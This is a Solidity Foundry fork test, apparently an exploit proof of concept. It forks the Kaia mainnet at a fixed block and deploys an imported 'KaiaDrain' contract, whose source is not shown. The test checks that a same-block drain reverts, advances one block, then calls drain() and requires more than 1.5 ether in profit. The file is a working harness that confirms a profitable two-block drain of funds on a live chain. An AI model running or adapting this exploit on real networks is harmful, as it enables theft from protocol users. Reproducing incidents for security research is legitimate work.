// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
import {KaiaDrain} from "../src/KaiaDrain.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function roll(uint256 newHeight) external;
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
}

contract Ex367ForkTest {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    receive() external payable {}

    function setUp() public {
        string memory rpc = vm.envOr("KAIA_RPC", string("https://public-en.node.kaia.io"));
        vm.createSelectFork(rpc, 236393763);
    }

    function testTwoBlockExploit() public {
        uint256 b0 = block.number;
        uint256 g0 = gasleft();
        KaiaDrain h = new KaiaDrain();
        uint256 gDeploy = g0 - gasleft();
        emit log_named_uint("deploy_gas", gDeploy);
        emit log_named_uint("minted", h.minted());
        emit log_named_uint("mint_block", h.mintBlock());
        // same-block drain MUST revert ("Modifiers: one block, one function" / next block required)
        (bool okSame,) = address(h).call(abi.encodeWithSelector(h.drain.selector));
        require(!okSame, "same-block drain unexpectedly succeeded");
        emit log_named_uint("same_block_drain_reverted", 1);
        vm.roll(b0 + 1);
        uint256 e0 = address(this).balance;
        uint256 g1 = gasleft();
        h.drain();
        uint256 gDrain = g1 - gasleft();
        emit log_named_uint("drain_gas", gDrain);
        emit log_named_uint("kaia_profit_wei", address(this).balance - e0);
        require(address(this).balance - e0 > 1.5 ether, "profit below expected");
    }
}
